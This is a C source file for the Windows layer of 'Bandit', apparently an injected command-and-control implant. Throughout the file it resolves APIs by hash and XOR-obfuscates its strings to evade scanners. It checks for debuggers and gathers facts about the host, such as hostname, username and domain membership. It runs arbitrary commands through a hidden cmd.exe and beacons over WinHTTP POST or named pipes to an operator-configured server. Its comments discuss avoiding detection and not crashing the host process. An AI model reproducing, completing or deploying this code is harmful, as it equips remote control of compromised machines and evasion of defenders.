/*
 * win.c — Windows x64 OS layer for Bandit.
 *
 * The PEB walk and the export resolver are carried over from
 * stub-src/shellcode/stub.c, where they were RUNTIME-verified on Windows 11
 * against GetModuleHandle/GetProcAddress with 0 mismatches. Everything below
 * them (WinHTTP, named pipe, exec, gates) is new and is compile-/link-verified
 * only — see bandit-src/README.md for the per-component status table.
 *
 * No Win32 API name and no DLL name appears as a plaintext literal: APIs come
 * from ror13 hashes over the export directory, and the one DLL Bandit has to
 * load by name is a compile-time XOR array (see X()).
 */
#include "bandit.h"

/* compile-time XOR so the characters never reach .rdata */
#define X(c) ((u8)((c) ^ 0x5A))

/* ror13 values. These are NOT hand-written: pkg/bandit's
 * TestAPIHashConstantsMatchROR13 parses every `H_<Name>` line out of this file
 * and recomputes it, so a typo is a failing test rather than an
 * unresolved-symbol mystery at runtime on a target. */
#define H_KERNEL32              0x6E2BCA17u  /* KERNEL32.DLL */
#define H_NTDLL                 0xAD74DBF2u  /* NTDLL.DLL    */
#define H_WINHTTP               0x6DB7628Cu  /* WINHTTP.DLL  */

#define H_VirtualAlloc          0x91AFCA54u
#define H_VirtualFree           0x030633ACu
#define H_VirtualProtect        0x7946C61Bu
#define H_Sleep                 0xDB2D49B0u
#define H_LoadLibraryA          0xEC0E4E8Eu
#define H_CloseHandle           0x0FFD97FBu
#define H_CreatePipe            0x170C8F80u
#define H_CreateProcessA        0x16B3FE72u
#define H_ReadFile              0x10FA6516u
#define H_WriteFile             0xE80A791Fu
#define H_WaitForSingleObject   0xCE05D9ADu
#define H_GetComputerNameA      0x96A4228Fu
#define H_GetEnvironmentVariableA 0xF2E1A963u
#define H_GetSystemInfo         0x90D3970Fu
#define H_GlobalMemoryStatusEx  0x09C13FBAu
#define H_GetSystemTimeAsFileTime 0x89D7610Du
#define H_CreateFileA           0x7C0017A5u
#define H_WaitNamedPipeA        0x6415A041u
#define H_RtlExitUserThread     0xFF7F061Au

#define H_WinHttpOpen           0xD1026DBEu
#define H_WinHttpConnect        0x008AAE8Fu
#define H_WinHttpOpenRequest    0x8F34E1C1u
#define H_WinHttpSendRequest    0x98348882u
#define H_WinHttpReceiveResponse 0xDE22845Eu
#define H_WinHttpQueryDataAvailable 0xCEEBFF8Bu
#define H_WinHttpReadData       0xB24F660Fu
#define H_WinHttpCloseHandle    0x0B47C201u

/* ------------------------------------------------------------------ */
/* PEB / export resolver (verified in stub-src/shellcode)              */
/* ------------------------------------------------------------------ */

#define PEB_LDR_OFF            0x18
#define PEB_BEINGDEBUGGED_OFF  0x02
#define LDR_INLOADORDER_OFF    0x10
#define LDRENTRY_DLLBASE_OFF   0x30
#define LDRENTRY_BASENAME_OFF  0x58

static u8 *peb_base(void) {
    void *p;
    __asm__ __volatile__("movq %%gs:0x60, %0" : "=r"(p));
    return (u8 *)p;
}

static u8 upc(u8 c) { return (c >= 'a' && c <= 'z') ? (u8)(c - 0x20) : c; }

static u32 hash_wide(const u16 *s, u32 len_bytes) {
    u32 h = 0, n = len_bytes / 2, i;
    for (i = 0; i < n; i++) {
        h = (h >> 13) | (h << 19);
        h += upc((u8)(s[i] & 0xFF));
    }
    return h;
}

static void *find_module(u32 name_hash) {
    u8 *peb = peb_base();
    u8 *ldr, *head, *cur;
    if (!peb) return NULLPTR;
    ldr = *(u8 **)(peb + PEB_LDR_OFF);
    if (!ldr) return NULLPTR;
    head = ldr + LDR_INLOADORDER_OFF;
    cur = *(u8 **)head;
    while (cur && cur != head) {
        void *dll_base = *(void **)(cur + LDRENTRY_DLLBASE_OFF);
        u16 nlen = *(u16 *)(cur + LDRENTRY_BASENAME_OFF);
        u16 *nbuf = *(u16 **)(cur + LDRENTRY_BASENAME_OFF + 0x08);
        if (dll_base && nbuf && hash_wide(nbuf, nlen) == name_hash) return dll_base;
        cur = *(u8 **)cur;
    }
    return NULLPTR;
}

static void *find_export(void *mod, u32 fn_hash) {
    u8 *base = (u8 *)mod;
    u8 *nt, *exp;
    u32 e_lfanew, exp_rva, exp_size, num_names, funcs_rva, names_rva, ords_rva, i;
    u32 *names, *funcs;
    u16 *ords;

    if (!mod) return NULLPTR;
    e_lfanew = *(u32 *)(base + 0x3C);
    nt = base + e_lfanew;
    exp_rva = *(u32 *)(nt + 0x18 + 0x70);
    exp_size = *(u32 *)(nt + 0x18 + 0x74);
    if (!exp_rva) return NULLPTR;
    exp = base + exp_rva;

    num_names = *(u32 *)(exp + 0x18);
    funcs_rva = *(u32 *)(exp + 0x1C);
    names_rva = *(u32 *)(exp + 0x20);
    ords_rva  = *(u32 *)(exp + 0x24);
    names = (u32 *)(base + names_rva);
    ords  = (u16 *)(base + ords_rva);
    funcs = (u32 *)(base + funcs_rva);

    for (i = 0; i < num_names; i++) {
        const char *nm = (const char *)(base + names[i]);
        if (ror13(nm) == fn_hash) {
            u32 rva = funcs[ords[i]];
            if (rva >= exp_rva && rva < exp_rva + exp_size) return NULLPTR; /* forwarder */
            return base + rva;
        }
    }
    return NULLPTR;
}

void *os_resolve(u32 mod_hash, u32 fn_hash) {
    void *m = find_module(mod_hash);
    if (!m) return NULLPTR;
    return find_export(m, fn_hash);
}

/* k32 resolves a kernel32 export; the module lookup is cheap enough to repeat
 * and keeping it inline avoids a mutable global (see bandit.h R1). */
static void *k32(u32 fn_hash) { return os_resolve(H_KERNEL32, fn_hash); }

/* ------------------------------------------------------------------ */
/* memory, time, exit                                                  */
/* ------------------------------------------------------------------ */

#define MEM_COMMIT_RESERVE 0x3000
#define PAGE_RW            0x04
#define PAGE_RX            0x20
#define MEM_RELEASE        0x8000

void *os_alloc(u64 n) {
    void *(*va)(void *, u64, u32, u32) = (void *(*)(void *, u64, u32, u32))k32(H_VirtualAlloc);
    if (!va) return NULLPTR;
    return va(NULLPTR, n, MEM_COMMIT_RESERVE, PAGE_RW);
}

int os_protect_rx(void *p, u64 n) {
    int (*vp)(void *, u64, u32, u32 *) =
        (int (*)(void *, u64, u32, u32 *))k32(H_VirtualProtect);
    u32 old = 0;
    /* RW -> RX, never RWX: an RWX private region is the single loudest thing
     * this blob could ask the kernel for. */
    if (!vp || !p) return -1;
    return vp(p, n, PAGE_RX, &old) ? 0 : -1;
}

void os_release(void *p, u64 n) {
    int (*vf)(void *, u64, u32) = (int (*)(void *, u64, u32))k32(H_VirtualFree);
    (void)n;
    if (vf && p) vf(p, 0, MEM_RELEASE);
}

void os_sleep_ms(u32 ms) {
    void (*sl)(u32) = (void (*)(u32))k32(H_Sleep);
    if (sl) sl(ms);
}

void os_exit(int code) {
    void (*rx)(u64) = (void (*)(u64))os_resolve(H_NTDLL, H_RtlExitUserThread);
    /* RtlExitUserThread, not ExitProcess: an injected blob that kills its host
     * process is an incident report. If ntdll cannot be resolved there is
     * nothing safe left to call, so return and let the caller unwind. */
    if (rx) rx((u64)code);
}

u64 os_tick(void) {
    void (*gt)(u64 *) = (void (*)(u64 *))k32(H_GetSystemTimeAsFileTime);
    u64 ft = 0;
    if (gt) gt(&ft);           /* 100 ns units since 1601 — monotone across restarts */
    if (ft) return ft;
    __asm__ __volatile__("rdtsc" : "=A"(ft));
    return ft;
}

u32 os_pid(void) {
    u8 *peb = peb_base();
    /* TEB->ClientId.UniqueProcess at gs:0x40; cheaper and quieter than
     * GetCurrentProcessId, and it needs no export at all. */
    u64 v;
    (void)peb;
    __asm__ __volatile__("movq %%gs:0x40, %0" : "=r"(v));
    return (u32)v;
}

/* ------------------------------------------------------------------ */
/* host facts and keying gates                                         */
/* ------------------------------------------------------------------ */

int os_hostname(u8 *out, u64 cap) {
    int (*gc)(u8 *, u32 *) = (int (*)(u8 *, u32 *))k32(H_GetComputerNameA);
    u32 n = (u32)cap;
    if (!gc) return -1;
    if (!gc(out, &n)) return -1;
    return (int)n;
}

static int getenv_a(const u8 *name_obf, u64 name_n, u8 *out, u64 cap) {
    u32 (*ge)(const char *, char *, u32) =
        (u32 (*)(const char *, char *, u32))k32(H_GetEnvironmentVariableA);
    u8 nm[32];
    u64 i;
    u32 got;
    if (!ge || name_n >= sizeof(nm)) return -1;
    for (i = 0; i < name_n; i++) nm[i] = (u8)(name_obf[i] ^ 0x5A);
    nm[name_n] = 0;
    got = ge((const char *)nm, (char *)out, (u32)cap);
    if (got == 0 || got >= cap) return -1;
    return (int)got;
}

int os_username(u8 *out, u64 cap) {
    static const u8 O_USERNAME[] = { X('U'),X('S'),X('E'),X('R'),X('N'),X('A'),X('M'),X('E') };
    return getenv_a(O_USERNAME, sizeof(O_USERNAME), out, cap);
}

int os_domain_joined(void) {
    /* USERDNSDOMAIN is set by the Windows logon for a domain account. HONEST
     * LIMIT: this is weaker than NetGetJoinInformation (which would cost a
     * netapi32 load) — it answers "this session has a DNS domain", and it is
     * false for a machine-account/SYSTEM context on a joined host. */
    static const u8 O_UDD[] = { X('U'),X('S'),X('E'),X('R'),X('D'),X('N'),X('S'),
                                X('D'),X('O'),X('M'),X('A'),X('I'),X('N') };
    u8 buf[128];
    return getenv_a(O_UDD, sizeof(O_UDD), buf, sizeof(buf)) > 0;
}

u32 os_cpus(void) {
    void (*gsi)(u8 *) = (void (*)(u8 *))k32(H_GetSystemInfo);
    u8 si[64];
    if (!gsi) return 0;
    b_memset(si, 0, sizeof(si));
    gsi(si);
    return *(u32 *)(si + 0x20);   /* SYSTEM_INFO.dwNumberOfProcessors */
}

u64 os_ram_mb(void) {
    int (*gms)(u8 *) = (int (*)(u8 *))k32(H_GlobalMemoryStatusEx);
    u8 ms[64];
    if (!gms) return 0;
    b_memset(ms, 0, sizeof(ms));
    *(u32 *)ms = 64;              /* MEMORYSTATUSEX.dwLength */
    if (!gms(ms)) return 0;
    return *(u64 *)(ms + 0x08) / (1024 * 1024);   /* ullTotalPhys */
}

int os_debugged(void) {
    u8 *peb = peb_base();
    if (!peb) return 0;
    /* PEB->BeingDebugged. Deliberately NOT IsDebuggerPresent: same answer,
     * no export reference, nothing for an API-name scan to find. */
    return peb[PEB_BEINGDEBUGGED_OFF] != 0;
}

/* ------------------------------------------------------------------ */
/* exec — cmd.exe /c <command>, stdout+stderr over an anonymous pipe   */
/* ------------------------------------------------------------------ */

typedef struct { u32 nLength; u32 _p; void *lpSD; u32 bInherit; u32 _p2; } sec_attr_t;

typedef struct {
    u32 cb; u32 _p0;
    char *lpReserved; char *lpDesktop; char *lpTitle;
    u32 dwX, dwY, dwXSize, dwYSize, dwXCountChars, dwYCountChars, dwFillAttribute;
    u32 dwFlags;
    u16 wShowWindow, cbReserved2; u32 _p1;
    u8 *lpReserved2;
    void *hStdInput, *hStdOutput, *hStdError;
} startup_t;

typedef struct { void *hProcess, *hThread; u32 dwPid, dwTid; } procinfo_t;

#define STARTF_USESTDHANDLES 0x00000100
#define CREATE_NO_WINDOW     0x08000000
#define HANDLE_FLAG_INHERIT  0x00000001

int os_exec(const u8 *cmd, u64 len, void (*out)(void *, const u8 *, u64), void *ctx) {
    static const u8 O_SHELL[] = { X('c'),X('m'),X('d'),X('.'),X('e'),X('x'),X('e'),
                                  X(' '),X('/'),X('c'),X(' ') };
    int (*cp)(void **, void **, sec_attr_t *, u32) =
        (int (*)(void **, void **, sec_attr_t *, u32))k32(H_CreatePipe);
    int (*cproc)(const char *, char *, void *, void *, int, u32, void *, const char *,
                 startup_t *, procinfo_t *) =
        (int (*)(const char *, char *, void *, void *, int, u32, void *, const char *,
                 startup_t *, procinfo_t *))k32(H_CreateProcessA);
    int (*rf)(void *, u8 *, u32, u32 *, void *) =
        (int (*)(void *, u8 *, u32, u32 *, void *))k32(H_ReadFile);
    int (*ch)(void *) = (int (*)(void *))k32(H_CloseHandle);
    u32 (*wfso)(void *, u32) = (u32 (*)(void *, u32))k32(H_WaitForSingleObject);

    void *rd = NULLPTR, *wr = NULLPTR;
    sec_attr_t sa;
    startup_t si;
    procinfo_t pi;
    u8 *line;
    u64 i;
    int rc = -1;

    if (!cp || !cproc || !rf || !ch || !wfso) return -1;
    if (len > 8192) return -1;

    line = (u8 *)os_alloc(sizeof(O_SHELL) + len + 2);
    if (!line) return -1;
    for (i = 0; i < sizeof(O_SHELL); i++) line[i] = (u8)(O_SHELL[i] ^ 0x5A);
    b_memcpy(line + sizeof(O_SHELL), cmd, len);
    line[sizeof(O_SHELL) + len] = 0;

    b_memset(&sa, 0, sizeof(sa));
    sa.nLength = (u32)sizeof(sa);
    sa.bInherit = 1;
    if (!cp(&rd, &wr, &sa, 0)) goto done;

    b_memset(&si, 0, sizeof(si));
    si.cb = (u32)sizeof(si);
    si.dwFlags = STARTF_USESTDHANDLES;
    si.hStdOutput = wr;
    si.hStdError = wr;
    b_memset(&pi, 0, sizeof(pi));

    if (!cproc(NULLPTR, (char *)line, NULLPTR, NULLPTR, 1, CREATE_NO_WINDOW,
               NULLPTR, NULLPTR, &si, &pi)) {
        ch(rd); ch(wr);
        goto done;
    }
    ch(wr);   /* the child owns the write end; without this ReadFile never ends */

    for (;;) {
        u8 chunk[1024];
        u32 got = 0;
        if (!rf(rd, chunk, (u32)sizeof(chunk), &got, NULLPTR) || got == 0) break;
        if (out) out(ctx, chunk, got);
    }
    wfso(pi.hProcess, 15000);
    ch(pi.hThread); ch(pi.hProcess); ch(rd);
    rc = 0;

done:
    b_memset(line, 0, sizeof(O_SHELL) + len + 2);
    os_release(line, sizeof(O_SHELL) + len + 2);
    return rc;
}

/* ------------------------------------------------------------------ */
/* transport: WinHTTP                                                  */
/* ------------------------------------------------------------------ */

#define WINHTTP_FLAG_SECURE          0x00800000u
#define WINHTTP_ACCESS_TYPE_NO_PROXY 1
#define WINHTTP_ACCESS_TYPE_DEFAULT  0   /* honours the system/WPAD proxy */

static void a2w(const u8 *a, u64 n, u16 *w) {
    u64 i;
    for (i = 0; i < n; i++) w[i] = (u16)a[i];
    w[n] = 0;
}

i64 tr_http(const bandit_cfg_t *c, const u8 *up, u64 up_len, u8 *dn, u64 cap) {
    static const u8 O_WINHTTP[] = { X('w'),X('i'),X('n'),X('h'),X('t'),X('t'),X('p'),
                                    X('.'),X('d'),X('l'),X('l') };
    static const u8 O_POST[] = { X('P'),X('O'),X('S'),X('T') };
    static const u8 O_CT[] = { X('C'),X('o'),X('n'),X('t'),X('e'),X('n'),X('t'),X('-'),
                               X('T'),X('y'),X('p'),X('e'),X(':'),X(' '),
                               X('a'),X('p'),X('p'),X('l'),X('i'),X('c'),X('a'),X('t'),
                               X('i'),X('o'),X('n'),X('/'),X('j'),X('s'),X('o'),X('n') };
    void *(*ll)(const char *) = (void *(*)(const char *))k32(H_LoadLibraryA);
    void *wh;
    void *(*whOpen)(const u16 *, u32, const u16 *, const u16 *, u32);
    void *(*whConnect)(void *, const u16 *, u16, u32);
    void *(*whOpenReq)(void *, const u16 *, const u16 *, const u16 *, const u16 *,
                       const u16 **, u32);
    int (*whSend)(void *, const u16 *, u32, void *, u32, u32, u64);
    int (*whRecv)(void *, void *);
    int (*whAvail)(void *, u32 *);
    int (*whRead)(void *, u8 *, u32, u32 *);
    int (*whClose)(void *);

    u8 nm[16];
    u16 whost[BANDIT_HOST_MAX + 1], wpath[BANDIT_PATH_MAX + 1], wverb[8], wct[48];
    void *hs = NULLPTR, *hc = NULLPTR, *hr = NULLPTR;
    u64 i, total = 0;
    i64 rc = -1;

    if (!ll) return -1;
    for (i = 0; i < sizeof(O_WINHTTP); i++) nm[i] = (u8)(O_WINHTTP[i] ^ 0x5A);
    nm[sizeof(O_WINHTTP)] = 0;
    wh = ll((const char *)nm);
    if (!wh) return -1;

    whOpen    = (void *(*)(const u16 *, u32, const u16 *, const u16 *, u32))find_export(wh, H_WinHttpOpen);
    whConnect = (void *(*)(void *, const u16 *, u16, u32))find_export(wh, H_WinHttpConnect);
    whOpenReq = (void *(*)(void *, const u16 *, const u16 *, const u16 *, const u16 *,
                           const u16 **, u32))find_export(wh, H_WinHttpOpenRequest);
    whSend    = (int (*)(void *, const u16 *, u32, void *, u32, u32, u64))find_export(wh, H_WinHttpSendRequest);
    whRecv    = (int (*)(void *, void *))find_export(wh, H_WinHttpReceiveResponse);
    whAvail   = (int (*)(void *, u32 *))find_export(wh, H_WinHttpQueryDataAvailable);
    whRead    = (int (*)(void *, u8 *, u32, u32 *))find_export(wh, H_WinHttpReadData);
    whClose   = (int (*)(void *))find_export(wh, H_WinHttpCloseHandle);
    if (!whOpen || !whConnect || !whOpenReq || !whSend || !whRecv || !whAvail ||
        !whRead || !whClose) return -1;

    a2w(c->host, c->host_len, whost);
    a2w(c->path, c->path_len, wpath);
    {
        u8 tmp[8];
        for (i = 0; i < sizeof(O_POST); i++) tmp[i] = (u8)(O_POST[i] ^ 0x5A);
        a2w(tmp, sizeof(O_POST), wverb);
    }
    {
        u8 tmp[48];
        for (i = 0; i < sizeof(O_CT); i++) tmp[i] = (u8)(O_CT[i] ^ 0x5A);
        a2w(tmp, sizeof(O_CT), wct);
    }

    /* NULL user agent = WinHTTP's own default. A hand-written browser UA that
     * does not match the TLS ClientHello this stack emits is a stronger
     * correlation signal than no UA at all — pitfall 22's rule applied to a
     * second field. Operators who want a matching pair put a redirector in
     * front and rewrite there. */
    hs = whOpen(NULLPTR, WINHTTP_ACCESS_TYPE_DEFAULT, NULLPTR, NULLPTR, 0);
    if (!hs) return -1;
    hc = whConnect(hs, whost, c->port, 0);
    if (!hc) goto out;
    hr = whOpenReq(hc, wverb, wpath, NULLPTR, NULLPTR, NULLPTR,
                   (c->port == 443) ? WINHTTP_FLAG_SECURE : 0);
    if (!hr) goto out;
    if (!whSend(hr, wct, 0xFFFFFFFFu, (void *)up, (u32)up_len, (u32)up_len, 0)) goto out;
    if (!whRecv(hr, NULLPTR)) goto out;

    for (;;) {
        u32 avail = 0, got = 0;
        if (!whAvail(hr, &avail) || avail == 0) break;
        if (total + avail > cap) avail = (u32)(cap - total);
        if (avail == 0) break;
        if (!whRead(hr, dn + total, avail, &got) || got == 0) break;
        total += got;
    }
    rc = (i64)total;

out:
    if (hr) whClose(hr);
    if (hc) whClose(hc);
    if (hs) whClose(hs);
    return rc;
}

/* ------------------------------------------------------------------ */
/* transport: named pipe (local plane)                                 */
/* ------------------------------------------------------------------ */

#define GENERIC_RW        0xC0000000u
#define OPEN_EXISTING     3
#define INVALID_HANDLE    ((void *)(i64)-1)

i64 tr_local(const bandit_cfg_t *c, const u8 *up, u64 up_len, u8 *dn, u64 cap) {
    void *(*cf)(const char *, u32, u32, void *, u32, u32, void *) =
        (void *(*)(const char *, u32, u32, void *, u32, u32, void *))k32(H_CreateFileA);
    int (*wnp)(const char *, u32) = (int (*)(const char *, u32))k32(H_WaitNamedPipeA);
    int (*wf)(void *, const u8 *, u32, u32 *, void *) =
        (int (*)(void *, const u8 *, u32, u32 *, void *))k32(H_WriteFile);
    int (*rf)(void *, u8 *, u32, u32 *, void *) =
        (int (*)(void *, u8 *, u32, u32 *, void *))k32(H_ReadFile);
    int (*ch)(void *) = (int (*)(void *))k32(H_CloseHandle);
    u8 name[BANDIT_PIPE_MAX + 1];
    u8 hdr[4];
    void *h;
    u32 wrote = 0, got = 0;
    u64 want, total;

    if (!cf || !wnp || !wf || !rf || !ch) return -1;
    if (c->pipe_len == 0 || c->pipe_len > BANDIT_PIPE_MAX) return -1;
    b_memcpy(name, c->pipe, c->pipe_len);
    name[c->pipe_len] = 0;

    wnp((const char *)name, 5000);
    h = cf((const char *)name, GENERIC_RW, 0, NULLPTR, OPEN_EXISTING, 0, NULLPTR);
    if (h == INVALID_HANDLE || !h) return -1;

    /* [4-byte LE length][frame] — same framing as the AF_UNIX plane, so one
     * handler implementation serves both (see the note in bandit.h) */
    hdr[0] = (u8)up_len; hdr[1] = (u8)(up_len >> 8);
    hdr[2] = (u8)(up_len >> 16); hdr[3] = (u8)(up_len >> 24);
    if (!wf(h, hdr, 4, &wrote, NULLPTR) || wrote != 4) { ch(h); return -1; }
    if (!wf(h, up, (u32)up_len, &wrote, NULLPTR) || wrote != (u32)up_len) { ch(h); return -1; }

    total = 0;
    while (total < 4) {
        if (!rf(h, hdr + total, (u32)(4 - total), &got, NULLPTR) || got == 0) { ch(h); return 0; }
        total += got;
    }
    want = (u64)hdr[0] | ((u64)hdr[1] << 8) | ((u64)hdr[2] << 16) | ((u64)hdr[3] << 24);
    if (want == 0 || want > cap) { ch(h); return 0; }

    total = 0;
    while (total < want) {
        if (!rf(h, dn + total, (u32)(want - total), &got, NULLPTR) || got == 0) break;
        total += got;
    }
    ch(h);
    return (total == want) ? (i64)total : 0;
}
